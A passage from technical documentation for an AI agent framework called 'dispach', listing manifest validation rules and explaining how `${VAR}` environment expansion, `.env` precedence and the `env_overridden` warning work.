   `window - reserveOutput`. Values ordered for the old ladder (`trim` first) are refused as
   `manifest_thresholds_legacy_order`, which names the rewrite rather than blaming a field.
4. `tools.budget.reserveWrite` must be less than `budget.max`.
5. A `pinned` slug no provider resolves is a **warning**, not a failure (0.1.3): the tool is absent
   and the slug is named, by the tool registry at agent construction.
6. Every `phases.*.allow` entry must match at least one resolved tool, or be `*`. Checked at agent
   construction, where "resolved" is knowable, so `validate` does not perform it.
7. `entry: true` marks the starting phase. Not enforced as exactly one: the first phase declaring it
   wins, and with none the first declared phase is the entry.
8. Every schedule must have a `deliver` target or explicit `none`.
9. Every `channels[].id` referenced by `delivery` must exist.
10. `context.files` must all exist and be readable.
11. `reserveOutput` must be less than `window`.
12. Plugin `dispachApi` ranges must satisfy the host version. Checked by the plugin loader
    (`plugins/loader.ts`) when the plugin is loaded, not by `validate.ts`.

Rule 2 exists because a manifest is a file people paste into issues.

---

## Environment expansion

`${VAR}` expands anywhere in a string value, at load, from `process.env`. An unset variable
referenced in a required field fails the load naming the variable; it does not expand to
an empty string and fail later as a confusing auth error.

**Use it for secrets, and prefer a literal for everything else.** `apiKeyEnv` names a variable
because a key must never be in the file; `model.main.id` and `model.main.baseUrl` are facts about
the agent and belong in the file a person reads to understand it. A generated manifest writes them
literally. Behind a variable they cost three things: `readManifestHeader` does not expand (so every
agent listed as `${MODEL_ID}` and the picker could not tell two apart), any `.env` on the machine
could change which model ran (and with it the resolved `contextWindow`, `thinking` and
`promptStyle`, since all three derive from the id), and `validate` checked whichever agent the
ambient environment happened to describe. Expansion still works everywhere; it is not the default.

`.env` next to the manifest is loaded if present. Real environment always wins: an operator's
explicit export has to beat a committed file, or a container cannot configure the agent it runs.

Precedence under the `dispach` binary is **export → the agent's own `.env` → a `.env` in the
directory the command was run from**. The last of those is demoted by the CLI before core sees it: a
`.env` file configures its own project, and an agent living in the home sandbox is not part of that
project. An embedder gets core's plain rule, where a container's environment wins.

**A variable where the two disagree is reported**, as an `env_overridden` warning on the agent,
naming it and showing both values (values withheld when the name looks like a secret). The layering
is right and the silence was not: an agent whose own `.env` named one model ran a whole session on
another because the binary was launched from a directory whose `.env` said so, and the banner
reported the model actually in use: correct, and useless to whoever had just written the other one.
